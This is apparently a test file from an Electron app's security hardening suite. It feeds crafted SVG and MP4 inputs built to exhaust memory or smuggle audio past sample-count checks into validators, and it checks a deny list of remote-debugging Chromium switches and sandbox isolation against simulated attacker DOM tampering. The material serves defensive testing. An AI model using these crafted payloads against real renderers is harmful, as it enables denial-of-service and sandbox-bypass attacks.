  // 2. SVG pre-decode bypasses: aspect-ratio multiplication, SMIL animation elements, % sizing, and CSS filter/font/transform.
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="8000" viewBox="0 0 1 10"/>'), "image/svg+xml").ok,
    false,
    "SVG viewBox aspect-ratio multiplication (8000x80000) must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><set attributeName="width" to="5000" begin="0s"/></svg>'), "image/svg+xml").ok,
    false,
    "SVG SMIL <set> animation element must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><animate attributeName="height" to="5000" dur="1s"/></svg>'), "image/svg+xml").ok,
    false,
    "SVG SMIL <animate> element must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="100000%" height="100000%"/>'), "image/svg+xml").ok,
    false,
    "SVG unbounded percentage width/height must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="400%" height="400%"/>'), "image/svg+xml").ok,
    false,
    "SVG 400% x 400% percentage dimensions exceeding max surface area must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%" viewBox="0 0 64 64"/>'), "image/svg+xml").ok,
    true,
    "responsive SVG with 100% x 100% dimensions within max surface area must remain allowed",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" style="filter:blur(500px)"/></svg>'), "image/svg+xml").ok,
    false,
    "SVG inline style CSS filter on child elements must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64" viewBox="0 0 64 64"><rect width="64" height="64" style="fill:#0f0"/></svg>'), "image/svg+xml").ok,
    true,
    "normal bounded SVG with viewBox and fill style must remain allowed",
  );

  // 3. Live DOM SVG createElementNS & DOMImplementation.createDocument blocking.
  const SVG_NS = "http://www.w3.org/2000/svg";
  for (const tag of ["use", "filter", "feGaussianBlur", "feMorphology", "foreignObject", "set", "animate", "animateTransform", "svg:use"]) {
    assert.equal(isBlockedSandboxSvgTag(SVG_NS, tag), true, `SVG <${tag}> must be blocked in createElementNS`);
  }
  assert.equal(isBlockedSandboxSvgTag(SVG_NS, "rect"), false, "benign SVG <rect> remains allowed");
  assert.equal(isBlockedSandboxSvgTag("http://www.w3.org/1999/xhtml", "use"), false, "non-SVG namespace is unaffected");
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("FileReader"), "FileReader must be blocked in reused frames");

  // 4. Child-process runtime tests for OfflineAudioContext concurrency cap, WebGL2 drawingBufferStorage
  // BPP persistence across canvas resizes, and reused-frame epoch isolation (documentElement, adoptedStyleSheets, non-DOM on*).
  const audioBudgetUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const graphicsBudgetUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const frameSandboxUrl = pathToFileURL(resolve(process.cwd(), "shared", "frame-sandbox.ts")).href;
  const childScript = `
    import assert from "node:assert/strict";
    import { installAudioAllocationGuards, MAX_LIVE_OFFLINE_AUDIO_CONTEXTS } from ${JSON.stringify(audioBudgetUrl)};
    import { installGraphicsAllocationGuards } from ${JSON.stringify(graphicsBudgetUrl)};
    import { installScopedEventListeners } from ${JSON.stringify(frameSandboxUrl)};

    // A. OfflineAudioContext concurrency cap & release on startRendering completion.
    class FakeOac {
      constructor(ch, len, sr) { this.numberOfChannels = ch; this.length = len; this.sampleRate = sr; }
      startRendering() { return Promise.resolve({ numberOfChannels: this.numberOfChannels, length: this.length, sampleRate: this.sampleRate }); }
    }
    let allowCtx = true;
    installAudioAllocationGuards({
      OfflineAudioContextCtor: FakeOac,
      maxLiveOfflineAudioContexts: 2,
      allowUntrustedContext: () => allowCtx,
    });
    assert.equal(MAX_LIVE_OFFLINE_AUDIO_CONTEXTS, 16);
    const o1 = new globalThis.OfflineAudioContext(1, 128, 48000);
    const o2 = new globalThis.OfflineAudioContext(1, 128, 48000);
    assert.throws(() => new globalThis.OfflineAudioContext(1, 128, 48000), /Active OfflineAudioContext limit exceeded/);
    await o1.startRendering();
    const o3 = new globalThis.OfflineAudioContext(1, 128, 48000);
    assert.ok(o3);
    allowCtx = false;
    assert.throws(() => new globalThis.OfflineAudioContext(1, 128, 48000), /disabled while no evaluation is active/);
    await o2.startRendering();
    await o3.startRendering();

    // B. WebGL2 drawingBufferStorage format upgrade persists across canvas.width/height resizes.
    class FakeWebGL2 {
      constructor() { this.drawingBufferWidth = 100; this.drawingBufferHeight = 100; this.drawingBufferFormat = 0x8058; }
      drawingBufferStorage(fmt, w, h) { this.drawingBufferFormat = fmt; this.drawingBufferWidth = w; this.drawingBufferHeight = h; }
    }
    class FakeCanvas {
      constructor() { this._w = 100; this._h = 100; this._ctx = null; }
      get width() { return this._w; }
      set width(v) { this._w = v; }
      get height() { return this._h; }
      set height(v) { this._h = v; }
      getContext() { return (this._ctx ??= new FakeWebGL2()); }
    }
    globalThis.WebGL2RenderingContext = FakeWebGL2;
    globalThis.HTMLCanvasElement = FakeCanvas;
    installGraphicsAllocationGuards();
    const c = new FakeCanvas();
    const gl = c.getContext("webgl2", { antialias: false, depth: false });
    gl.drawingBufferStorage(0x881a /* RGBA16F */, 2, 2);
    // 4096 x 4096 x 8 BPP (RGBA16F) = 128 MiB > 64 MiB single-alloc cap must now throw on resize!
    c.width = 4096;
    assert.throws(() => { c.height = 4096; }, /per-surface limit|limit exceeded/i);

    // C. Reused-frame epoch isolation: documentElement pruning, adoptedStyleSheets clearing, and unconditional on* epoch wrapping.
    class FakeNode {
      constructor(name) { this.name = name; this.children = []; this._onclick = null; }
      get firstChild() { return this.children[0] ?? null; }
      get nextSibling() {
        if (!this.parent) return null;
        const idx = this.parent.children.indexOf(this);
        return idx >= 0 ? (this.parent.children[idx + 1] ?? null) : null;
      }
      appendChild(n) { n.parent = this; this.children.push(n); return n; }
      removeChild(n) { const i = this.children.indexOf(n); if (i >= 0) this.children.splice(i, 1); n.parent = null; }
    }
    class FakeMsgPort {
      constructor() { this._onmessage = null; }
      get onmessage() { return this._onmessage; }
      set onmessage(fn) { this._onmessage = fn; }
    }
    const baseHead = new FakeNode("head");
    const baseBody = new FakeNode("body");
    const baseCanvas = new FakeNode("canvas");
    baseBody.appendChild(baseCanvas);
    const docEl = new FakeNode("html");
    docEl.appendChild(baseHead);
    docEl.appendChild(baseBody);
    const fakeDoc = { documentElement: docEl, head: baseHead, body: baseBody, adoptedStyleSheets: ["evil-sheet"] };
    class FakeET { addEventListener() {} removeEventListener() {} }
    const fakeWin = {
      EventTarget: FakeET,
      Node: FakeNode,
      MessagePort: FakeMsgPort,
      document: fakeDoc,
      onclick: null,
    };
    const scoped = installScopedEventListeners({ target: fakeWin, label: "EpochTest", pruneAddedDomNodes: true });
    const injectedOnDocEl = new FakeNode("style");
    docEl.appendChild(injectedOnDocEl);
    let portFired = 0;
    const port = new FakeMsgPort();
    port.onmessage = () => { portFired++; };
    port.onmessage({});
    assert.equal(portFired, 1, "MessagePort.onmessage must fire in its owning epoch");
    scoped.resetEpoch();
    assert.equal(docEl.children.includes(injectedOnDocEl), false, "nodes appended to documentElement must be pruned on resetEpoch");
    assert.deepEqual(fakeDoc.adoptedStyleSheets, [], "document.adoptedStyleSheets must be cleared on resetEpoch");
    port.onmessage({});
    assert.equal(portFired, 1, "MessagePort.onmessage from prior epoch must be a no-op after resetEpoch");
    console.log("PASS44_SANDBOX_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `Pass 44 child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS44_SANDBOX_OK/);

  // 5. Verify direct-argv dangerous/CDP switch stripping, inference response error redaction, and bridge inline base64 validation.
  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /for \(const sw of DANGEROUS_PACKAGED_CHROMIUM_SWITCHES\)\s*\{\s*app\.commandLine\.removeSwitch\(sw\);\s*\}/);
  assert.match(mainSrc, /findFatalPackagedChromiumSwitches\(process\.argv, app\.commandLine\)/);
  const { DANGEROUS_PACKAGED_CHROMIUM_SWITCHES } = await import("../../electron/ipc-guard.ts");
  assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes("remote-debugging-port"));
  assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes("remote-debugging-pipe"));
  assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes("remote-allow-origins"));
  assert.match(mainSrc, /if \(!e\.sender\.isDestroyed\(\)\) e\.sender\.send\(IPC\.dittoLoginCode, code\)/);
  const inferenceSrc = readFileSync(resolve(process.cwd(), "electron", "inference.ts"), "utf8");
  assert.match(inferenceSrc, /readRedactedResponseText\(res, MAX_CHAT_RESPONSE_BYTES, provider\.apiKey\)/);
  assert.match(inferenceSrc, /readRedactedResponseText\(res, MAX_MODELS_RESPONSE_BYTES, provider\.apiKey\)/);
  const bridgeSrc = readFileSync(resolve(process.cwd(), "electron", "bridge.ts"), "utf8");
  assert.match(bridgeSrc, /inline \$\{kind\} attachment must be non-empty valid base64/);
});

test("Pass 45: MP4 VisualSampleEntry/PCM/esds, SVG % viewBox & CSS Nesting, Canvas2D.filter, reused-frame document shadowing/deep pruning/Animation isolation, and Electron QA/TCC/Ditto/secrets hardening", () => {
  // 1. MP4 VisualSampleEntry smuggling (<1000 width, vSize=0, vide audio fourcc, qtVer 0 ch>32, headerless esds).
  {
    const box = (type: string, body: Uint8Array) => {
      const out = new Uint8Array(8 + body.length);
      new DataView(out.buffer).setUint32(0, out.length, false);
      out.set([type.charCodeAt(0), type.charCodeAt(1), type.charCodeAt(2), type.charCodeAt(3)], 4);
      out.set(body, 8);
      return out;
    };
    const concat = (...parts: Uint8Array[]) => {
      const len = parts.reduce((a, p) => a + p.length, 0);
      const out = new Uint8Array(len);
      let off = 0;
      for (const p of parts) { out.set(p, off); off += p.length; }
      return out;
    };
    const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
    const mvhd = new Uint8Array(20);
    new DataView(mvhd.buffer).setUint32(12, 48000, false);
    new DataView(mvhd.buffer).setUint32(16, 48000, false);
    const mdhd = new Uint8Array(20);
    new DataView(mdhd.buffer).setUint32(12, 48000, false);
    new DataView(mdhd.buffer).setUint32(16, 48000, false);
    const sounHdlr = new Uint8Array(12); sounHdlr.set([0x73, 0x6f, 0x75, 0x6e], 8);
    const videHdlr = new Uint8Array(12); videHdlr.set([0x76, 0x69, 0x64, 0x65], 8);
    const smallStts = new Uint8Array(16);
    new DataView(smallStts.buffer).setUint32(4, 1, false);
    new DataView(smallStts.buffer).setUint32(8, 1, false);
    new DataView(smallStts.buffer).setUint32(12, 1024, false);
    const decoyEntry = new Uint8Array(36);
    new DataView(decoyEntry.buffer).setUint32(0, 36, false);
    decoyEntry.set([0x72, 0x61, 0x77, 0x20], 4);
    new DataView(decoyEntry.buffer).setUint16(24, 2, false);
    new DataView(decoyEntry.buffer).setUint16(32, 48000, false);
    const decoyAudioTrak = box("trak", box("mdia", concat(
      box("mdhd", mdhd), box("hdlr", sounHdlr),
      box("minf", box("stbl", concat(
        box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), decoyEntry)),
        box("stts", smallStts),
      ))),
    )));
    const bigStsz = new Uint8Array(12);
    new DataView(bigStsz.buffer).setUint32(4, 100, false);
    new DataView(bigStsz.buffer).setUint32(8, 50000, false);

    // 1a. VisualSampleEntry with normal video width=320 (<1000) and audio esds (OTI 0x6b MP3) at +86.
    const audioEsdsBody = new Uint8Array([0, 0, 0, 0, 0x03, 0x12, 0, 1, 0, 0x04, 0x0d, 0x6b, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    const avcBody320 = new Uint8Array(78);
    new DataView(avcBody320.buffer).setUint16(24, 320, false); // VisualSampleEntry.width at +32 overall
    const avc320 = box("avc1", concat(avcBody320, box("esds", audioEsdsBody)));
    const mp4Smuggle320 = concat(ftyp, box("moov", concat(
      box("mvhd", mvhd),
      decoyAudioTrak,
      box("trak", box("mdia", concat(
        box("mdhd", mdhd), box("hdlr", videHdlr),
        box("minf", box("stbl", concat(
          box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), avc320)),
          box("stsz", bigStsz),
        ))),
      ))),
    )));
    assert.equal(estimateEncodedAudioSamples(mp4Smuggle320, 32_000_000, 48_000).ok, false, "vide track width=320 with +86 audio esds must fail closed");

    // 1b. VisualSampleEntry with width=1920 and +86 audio esds whose box size is 0 (extends to entryEnd).
    const avcBody1920 = new Uint8Array(78);
    new DataView(avcBody1920.buffer).setUint16(24, 1920, false);
    const sizeZeroEsds = new Uint8Array(8 + audioEsdsBody.length);
    sizeZeroEsds.set([0x65, 0x73, 0x64, 0x73], 4); // size=0, type="esds"
    sizeZeroEsds.set(audioEsdsBody, 8);
    const avcZero = box("avc1", concat(avcBody1920, sizeZeroEsds));
    const mp4SmuggleZero = concat(ftyp, box("moov", concat(
      box("mvhd", mvhd),
      decoyAudioTrak,
      box("trak", box("mdia", concat(
        box("mdhd", mdhd), box("hdlr", videHdlr),
        box("minf", box("stbl", concat(
          box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), avcZero)),
          box("stsz", bigStsz),
        ))),
      ))),
    )));
    assert.equal(estimateEncodedAudioSamples(mp4SmuggleZero, 32_000_000, 48_000).ok, false, "vide track with size=0 +86 audio esds must fail closed");

    // 1c. MP4 PCM qtVer=0 with ch=64 (>32) must fail closed rather than silently defaulting to 2ch.
    const pcm64Entry = new Uint8Array(36);
    new DataView(pcm64Entry.buffer).setUint32(0, 36, false);
    pcm64Entry.set([0x74, 0x77, 0x6f, 0x73], 4); // twos
    new DataView(pcm64Entry.buffer).setUint16(24, 64, false); // 64 channels
    new DataView(pcm64Entry.buffer).setUint16(32, 44100, false);
    const mp4Pcm64 = concat(ftyp, box("moov", concat(
      box("mvhd", mvhd),
      box("trak", box("mdia", concat(
        box("mdhd", mdhd), box("hdlr", sounHdlr),
        box("minf", box("stbl", concat(
          box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), pcm64Entry)),
          box("stts", smallStts),
        ))),
      ))),
    )));
    assert.equal(estimateEncodedAudioSamples(mp4Pcm64, 32_000_000, 48_000).ok, false, "MP4 qtVer=0 ch=64 must fail closed");
  }

  // 2. SVG percentage viewBox bypasses and CSS Nesting / aspect-ratio bypasses.
  {
    const enc = (s: string) => new TextEncoder().encode(s);
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="1%" viewBox="0 0 1 1000"></svg>')).ok,
      false,
      "width=4096 + height=1% + skewed viewBox must fail aspect-ratio derivation",
    );
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg" width="400%" viewBox="0 0 1 1000"></svg>')).ok,
      false,
      "width=400% + omitted height + skewed viewBox must fail aspect-ratio derivation",
    );
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg" height="400%" viewBox="0 0 1000 1"></svg>')).ok,
      false,
      "height=400% + omitted width + skewed viewBox must fail aspect-ratio derivation",
    );
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg" width="1%" height="1%" viewBox="0 0 65536 65536"></svg>')).ok,
      false,
      "percentage width/height must still enforce viewBox area cap",
    );
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg"><style>svg{&amp;{}width:65536px;&amp;{}height:65536px}</style></svg>')).ok,
      false,
      "CSS Nesting } delimiter before width/height must be rejected",
    );
    assert.equal(
      inspectSvgPayload(enc('<svg xmlns="http://www.w3.org/2000/svg" width="4096" style="aspect-ratio: 1 / 1000"></svg>')).ok,
      false,
      "SVG CSS aspect-ratio must be rejected",
    );
  }

  // 3. Canvas2D.filter guard + reused-frame document shadowing, deep DOM pruning, baseline <style> restoration,
  //    attachShadow blocking, and Animation.prototype.cancel/oncancel isolation.
  const childScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";
    import { installScopedEventListeners } from "./shared/frame-sandbox.ts";

    // A. CanvasRenderingContext2D.prototype.filter blocks SVG data: URLs with oversized filters.
    class FakeCtx2D {
      constructor() { this._filter = "none"; }
      get filter() { return this._filter; }
      set filter(v) { this._filter = v; }
    }
    globalThis.CanvasRenderingContext2D = FakeCtx2D;
    installGraphicsAllocationGuards();
    const ctx = new FakeCtx2D();
    ctx.filter = "blur(2px)";
    assert.equal(ctx.filter, "blur(2px)");
    assert.throws(() => {
      ctx.filter = 'url("data:image/svg+xml,<svg xmlns=\\'http://www.w3.org/2000/svg\\'><filter id=\\'f\\'><feGaussianBlur stdDeviation=\\'10000\\'/></filter></svg>#f")';
    }, /Canvas2D\\.filter|filter|stdDeviation/i);

    // B. Reused-frame epoch isolation survives own-property shadowing on document, prunes nested descendants,
    //    restores baseline <style> textContent, disables attachShadow/getAnimations, and cancels Animations safely.
    class FakeNode {
      constructor(name, text = "") { this._name = name; this._text = text; this.children = []; this.parent = null; }
      get nodeName() { return this._name; }
      get textContent() { return this._text; }
      set textContent(v) { this._text = String(v); }
      get firstChild() { return this.children[0] ?? null; }
      get nextSibling() {
        if (!this.parent) return null;
        const idx = this.parent.children.indexOf(this);
        return idx >= 0 ? (this.parent.children[idx + 1] ?? null) : null;
      }
      appendChild(n) { n.parent = this; this.children.push(n); return n; }
      removeChild(n) { const i = this.children.indexOf(n); if (i >= 0) this.children.splice(i, 1); n.parent = null; }
    }
    class FakeElement extends FakeNode {
      animate() { return {}; }
      attachShadow() { return {}; }
      getAnimations() { return ["leaked"]; }
    }
    let cancelCalls = 0;
    class FakeAnimation {
      constructor() { this._oncancel = null; }
      get oncancel() { return this._oncancel; }
      set oncancel(fn) { this._oncancel = fn; }
      cancel() { cancelCalls++; if (this._oncancel) this._oncancel({}); }
    }
    class FakeStyle extends FakeNode {
      constructor(text, disabled = false, media = "") {
        super("STYLE", text);
        this._disabled = disabled;
        this._media = media;
      }
      get disabled() { return this._disabled; }
      set disabled(v) { this._disabled = Boolean(v); }
      get media() { return this._media; }
      set media(v) { this._media = String(v); }
    }
    const baseHead = new FakeNode("HEAD");
    const baseStyle = new FakeStyle("canvas{width:100%}", true, "print");
    baseHead.appendChild(baseStyle);
    const baseBody = new FakeNode("BODY");
    const baseCanvas = new FakeNode("CANVAS");
    baseBody.appendChild(baseCanvas);
    const docEl = new FakeNode("HTML");
    docEl.appendChild(baseHead);
    docEl.appendChild(baseBody);
    const anim = new FakeAnimation();
    class FakeDoc {
      constructor() { this._sheets = []; this._docEl = docEl; this._head = baseHead; this._body = baseBody; }
      get documentElement() { return this._docEl; }
      get head() { return this._head; }
      get body() { return this._body; }
      get adoptedStyleSheets() { return this._sheets; }
      set adoptedStyleSheets(v) { this._sheets = v; }
      getAnimations() { return [anim]; }
    }
    const doc = new FakeDoc();
    class FakeET { addEventListener() {} removeEventListener() {} }
    class FakeMQL { addListener() {} removeListener() {} }
    const fakeWin = {
      EventTarget: FakeET,
      Node: FakeNode,
      Element: FakeElement,
      HTMLStyleElement: FakeStyle,
      Document: FakeDoc,
      Animation: FakeAnimation,
      MediaQueryList: FakeMQL,
      document: doc,
    };
    const scoped = installScopedEventListeners({ target: fakeWin, label: "Pass45Test", pruneAddedDomNodes: true });
    // Attacker mutates baseline <style> (text, disabled, media), injects nested node inside baseCanvas,
    // replaces document.body with an attacker root containing an injected <style> & inline handler,
    // poisons Animation.cancel & oncancel, adds adoptedStyleSheets, and shadows document.body / adoptedStyleSheets.
    baseStyle.textContent = "canvas{display:none!important}";
    baseStyle.disabled = false;
    baseStyle.media = "all";
    const nestedEvil = new FakeNode("STYLE", "evil");
    baseCanvas.appendChild(nestedEvil);
    const replacementBody = new FakeNode("BODY");
    const replacementEvilStyle = new FakeNode("STYLE", "body{display:none}");
    replacementBody.appendChild(replacementEvilStyle);
    replacementBody.onclick = () => {};
    doc._body = replacementBody;
    doc.adoptedStyleSheets = ["evil-sheet"];
    let oncancelRanInNewEpoch = false;
    anim.oncancel = () => { oncancelRanInNewEpoch = true; };
    anim.cancel = () => { throw new Error("shadowed cancel must not be invoked"); };
    Object.defineProperty(doc, "body", { value: new FakeNode("DIV"), configurable: false });
    Object.defineProperty(doc, "adoptedStyleSheets", { value: [], configurable: false });
    assert.throws(() => new FakeElement("DIV").attachShadow(), /disables Element\\.prototype\\.attachShadow/i);
    assert.deepEqual(new FakeElement("DIV").getAnimations(), []);
    assert.throws(() => new FakeMQL().addListener(), /disables MediaQueryList\\.prototype\\.addListener/i);

    scoped.resetEpoch();
    assert.equal(baseCanvas.children.includes(nestedEvil), false, "nested descendant inside baseline node must be pruned");
    assert.equal(replacementBody.children.includes(replacementEvilStyle), false, "injected node inside replacement document root must be pruned");
    assert.equal(replacementBody.onclick, null, "inline handler on replacement document root must be cleared");
    assert.equal(baseStyle.textContent, "canvas{width:100%}", "baseline <style> textContent must be restored");
    assert.equal(baseStyle.disabled, true, "baseline <style> original disabled state must be preserved");
    assert.equal(baseStyle.media, "print", "baseline <style> original media state must be preserved");
    assert.deepEqual(doc._sheets, [], "real adoptedStyleSheets must be cleared despite own-property shadowing");
    assert.equal(cancelCalls, 1, "native Animation.prototype.cancel must be called despite instance shadowing");
    assert.equal(oncancelRanInNewEpoch, false, "prior-epoch Animation.oncancel must not run inside new epoch");
    console.log("PASS45_SANDBOX_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `Pass 45 child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS45_SANDBOX_OK/);

  // 4. isDisposableQaProfileDir symlink-ancestor canonicalization & packaged QA TCC blocking.
  const tmpRoot = mkdtempSync(join(tmpdir(), "omnisynth-pass45-qa-"));
  try {
    const fakeDefaultUserData = join(tmpRoot, "default-user-data");
    mkdirSync(fakeDefaultUserData, { recursive: true });
    const symlinkToDefault = join(tmpRoot, "link-to-default");
    symlinkSync(fakeDefaultUserData, symlinkToDefault);
    assert.equal(
      isDisposableQaProfileDir(join(symlinkToDefault, "not-created-yet"), fakeDefaultUserData),
      false,
      "non-existent child beneath symlink targeting defaultUserData must be rejected",
    );
    assert.equal(
      isDisposableQaProfileDir(join(tmpRoot, "genuinely-disposable", "sub"), fakeDefaultUserData),
      true,
    );
  } finally {
    rmSync(tmpRoot, { recursive: true, force: true });
  }
  assert.equal(isPackagedQaCapabilityBlocked({ isPackaged: true, qaPort: "9333" }), true);
  assert.equal(isPackagedQaCapabilityBlocked({ isPackaged: true, qaPort: null }), false);
  assert.equal(isPackagedQaCapabilityBlocked({ isPackaged: false, qaPort: "9333" }), false);

  // 5. Verify Electron main/providers/ditto/secrets/conversation hardening wiring.
  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /const allowMicrophone = !qaPort;/);
  assert.match(mainSrc, /const qaUserData = resolvedQaUserData \?\? undefined;/);
  assert.match(mainSrc, /isPackagedQaCapabilityBlocked\(\{ isPackaged: app\.isPackaged, qaPort \}\)/);
  const providersSrc = readFileSync(resolve(process.cwd(), "electron", "providers.ts"), "utf8");
  assert.match(providersSrc, /if \(hasMatchingEndpointKey\(session\)\)/);
  assert.match(providersSrc, /if \(!apiKey\)\s*\{\s*throw new Error\("Ditto Router credentials do not match/);
  const secretsSrc = readFileSync(resolve(process.cwd(), "electron", "secrets.ts"), "utf8");
  assert.match(secretsSrc, /ensurePrivateDirNoFollow\(dir\)/);
  assert.match(secretsSrc, /hasLegacyPlaintext && safeStorage\.isEncryptionAvailable\(\)/);
  const convSrc = readFileSync(resolve(process.cwd(), "src", "lib", "conversation.ts"), "utf8");
  assert.match(convSrc, /turn\.id !== active\?\.id && !turn\.external/);
  const runSrc = readFileSync(resolve(process.cwd(), "src", "lib", "run.ts"), "utf8");
  assert.match(runSrc, /conversation\.begin\(prompt, attachments, input \? \{ external: true, source: input\.source \} : undefined\)/);
});

test("Pass 46: MP4 container-box recursion, SVG CDATA/viewBox/filter/CSS, frame CSSOM & singleton EventTargets, and packaged QA TCC/bridge/Ditto/conversation isolation", async () => {
  const { isPackagedQaFileReadBlocked } = await import("../../electron/ipc-guard.ts");
  const { bridgeDir, discoveryPath } = await import("../../shared/bridge-discovery.ts");

  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((s, p) => s + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
  const mvhd = new Uint8Array(20);
  new DataView(mvhd.buffer).setUint32(12, 48000, false);
  new DataView(mvhd.buffer).setUint32(16, 48000, false);
  const mdhd = new Uint8Array(20);
  new DataView(mdhd.buffer).setUint32(12, 48000, false);
  new DataView(mdhd.buffer).setUint32(16, 48000, false);
  const makeHdlr = (fourcc: string) => {
    const h = new Uint8Array(12);
    for (let i = 0; i < 4; i++) h[8 + i] = fourcc.charCodeAt(i);
    return box("hdlr", h);
  };
  const makeStts = (count: number, delta: number) => {
    const b = new Uint8Array(16);
    const dv = new DataView(b.buffer);
    dv.setUint32(4, 1, false);
    dv.setUint32(8, count, false);
    dv.setUint32(12, delta, false);
    return box("stts", b);
  };
  const makeStsz = (sizes: number[]) => {
    const b = new Uint8Array(12 + sizes.length * 4);
    const dv = new DataView(b.buffer);
    dv.setUint32(8, sizes.length, false);
    for (let i = 0; i < sizes.length; i++) dv.setUint32(12 + i * 4, sizes[i], false);
    return box("stsz", b);
  };
  // ESDS with AAC-LC 48kHz mono (OTI=0x40, ASC=0x11 0x88) and MP3 (OTI=0x6b).
  const aacEsds = box("esds", new Uint8Array([
    0, 0, 0, 0,
    0x03, 23, 0, 1, 0,
    0x04, 15, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0x05, 2, 0x11, 0x88,
  ]));
  const mp3Esds = box("esds", new Uint8Array([
    0, 0, 0, 0,
    0x03, 19, 0, 1, 0,
    0x04, 13, 0x6b, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
  ]));

  // 1a. MP4 Vector A: `soun` `mp4a` with decoy AAC `esds` + `sinf(esds[OTI=0x6b MP3])` must fail closed.
  const makeMp4aEntry = (...children: Uint8Array[]) => {
    const hdr = new Uint8Array(36);
    const dv = new DataView(hdr.buffer);
    for (let i = 0; i < 4; i++) hdr[4 + i] = "mp4a".charCodeAt(i);
    dv.setUint16(24, 1, false);
    dv.setUint16(32, 48000, false);
    const full = concatU8(hdr, ...children);
    new DataView(full.buffer).setUint32(0, full.length, false);
    const stsdBody = new Uint8Array(8 + full.length);
    new DataView(stsdBody.buffer).setUint32(4, 1, false);
    stsdBody.set(full, 8);
    return box("stsd", stsdBody);
  };
  for (const wrapper of ["sinf", "schi", "dinf", "udta", "tref"] as const) {
    const mp4SmuggledEsds = concatU8(
      ftyp,
      box("moov", concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(
          box("mdhd", mdhd),
          makeHdlr("soun"),
          box("minf", box("stbl", concatU8(
            makeMp4aEntry(aacEsds, box(wrapper, mp3Esds)),
            makeStts(1, 1024),
            makeStsz([360_000]),
          ))),
        ))),
      )),
    );
    assert.equal(
      estimateEncodedAudioSamples(mp4SmuggledEsds, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
      false,
      `MP4 mp4a decoy esds + ${wrapper}(esds[MP3]) must fail closed`,
    );
  }

  // 1b. MP4 Vector B: `vide` `avc1` (width=640) + `sinf(esds[MP3])` at VisualSampleEntry +86 must fail closed.
  const avc1Hdr = new Uint8Array(86);
  const avcDv = new DataView(avc1Hdr.buffer);
  for (let i = 0; i < 4; i++) avc1Hdr[4 + i] = "avc1".charCodeAt(i);
  avcDv.setUint16(24, 640, false);
  avcDv.setUint16(26, 480, false);
  for (const wrapper of ["sinf", "schi", "dinf", "udta"] as const) {
    const avc1Entry = concatU8(avc1Hdr, box(wrapper, mp3Esds));
    new DataView(avc1Entry.buffer).setUint32(0, avc1Entry.length, false);
    const stsdBody = new Uint8Array(8 + avc1Entry.length);
    new DataView(stsdBody.buffer).setUint32(4, 1, false);
    stsdBody.set(avc1Entry, 8);
    const mp4VisualWrap = concatU8(
      ftyp,
      box("moov", concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(
          box("mdhd", mdhd),
          makeHdlr("vide"),
          box("minf", box("stbl", concatU8(box("stsd", stsdBody), makeStts(1, 1024), makeStsz([360_000])))),
        ))),
      )),
    );
    assert.equal(
      estimateEncodedAudioSamples(mp4VisualWrap, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
      false,
